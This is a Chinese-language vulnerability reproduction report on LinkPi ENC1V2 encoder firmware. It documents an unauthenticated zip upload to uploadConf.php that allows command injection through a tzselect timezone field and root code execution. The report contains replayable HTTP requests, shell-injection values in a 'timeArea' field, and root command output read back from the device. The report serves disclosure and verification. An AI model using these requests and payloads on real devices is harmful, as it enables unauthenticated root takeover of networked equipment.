# VULN-uploadconf-tzselect-rce —— LinkPi ENC1V2 20260930 `uploadConf.php` 未认证 zip 上传 + `tzselect` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/webflex/link/upd/uploadConf.php` + `/link/shell/util/tzselect`（或同类脚本）
- 根因：
  - `uploadConf.php` 未鉴权即接受 zip 上传并解到 `/link/config/`；随后用请求里的 `timeZone` 等参数调用 tzselect 脚本（命令拼接），未转义。
  - zip 内容可覆盖 `/link/config/` 下任意文件。
- 触发：未认证 `POST /link/upd/uploadConf.php` 上传含 `misc/timezone/tzselect.json`（或注入字段）的 zip + 注入参数 → `GET /config/rce_conf.txt` 读回 `uid=0(root)`。
- 可观察现象（实测）：
  - `uploadConf.php` 返回 `{"isSuccess":true}`；`GET /config/rce_conf.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧，sha256 `8dc7a4f5e47f36117e10e04950cbcc07ba68f14f3922102f31a8a99ef80ab155`）、`poc/VULN-uploadconf-tzselect-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`/link/update` 0777、`/link/config` 0775，出厂即存在；busybox `unzip` 可用）。触发条件：访问 Web 端口 80。
- 顺带影响（同一端点，未单独出条目）：未认证覆盖 `/link/config/` 下任意文件（zip 内容直接解到 `/link/config/`）；zip 内若含 `auto/root.cron` 会被 `cp -a` 到 `/var/spool/cron/crontabs/root`（容器内 crond 未启动，该持久化路径未实测）。
- busybox `unzip` 是否允许 `../` 越界未测（本次只用包内 `misc/timezone/tzselect.json` 正路径）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadconf-tzselect-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadconf-tzselect-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rce_conf.txt` | 404 | 153 |
| 30 | `POST /link/upd/uploadConf.php` | 200 |  |
| 43 | `GET /config/rce_conf.txt` | 200 | 39 |
| 56 | `POST /link/upd/uploadConf.php` | 200 |  |
| 69 | `GET /config/rce_src.txt` | 200 | 2700 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=19341c8861b3ccd80f7c5194d6270cc0; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce_conf.txt` → 404

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadConf.php`（multipart，configs.zip 里 `misc/timezone/tzselect.json` 的 `timeArea` 注入）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 409
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln7cc739da9567493f8e81d4e0d60c7c08
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close

<body 构造（multipart/form-data；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="file"; filename="configs.zip"
Content-Type: application/zip

<configs.zip 内容（zipfile ZIP_DEFLATED）：唯一成员 misc/timezone/tzselect.json
  {"timeArea": "x; id > /link/config/rce_conf.txt; #", "timeCity": "y"}>
------vuln<bnd>--
（完整 409 字节原始 body 见 evidence/VULN-uploadconf-tzselect-rce.pcap；
 zip 由 poc 的 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 4 步：读回：`GET /config/rce_conf.txt` → `uid=0(root)`

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：再上传一次（`timeArea` 写 `/proc/net/tcp` 到 `rce_src.txt`）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 425
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln74619de9293747eeb57174f3f9b68d78
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close

<body 构造（multipart/form-data）> —— 与上一步同结构，仅 timeArea 换成
  "x; cat /proc/net/tcp > /link/config/rce_src.txt; #"
（完整 425 字节原始 body 见抓包；zip 由 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 6 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-42d38110cae8eeaca69dd55a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   9: 160011AC:0050 0141A8C0:7171 01 00000000:00000000 00:00000000 00000000     0        0 452961190 1 000000002c8d1710 20 4 30 10 -1
  10: 0100007F:B100 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-uploadconf-tzselect-rce.pcap`：**76 帧**；sha256 `8dc7a4f5e47f36117e10e04950cbcc07ba68f14f3922102f31a8a99ef80ab155`
- nonce：`RV-42d38110cae8eeaca69dd55a`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57195`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rce_conf.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/upd/uploadConf.php unauthenticated archive upload accepted: HTTP 200 body='{"isSuccess":true}'` |
| PASS | `readback: GET /config/rce_conf.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.22', 80, '192.168.65.1', 29041)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- zip 内 `../` 越界。
- `auto/root.cron` 持久化路径。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-uploadconf-tzselect-rce.md`
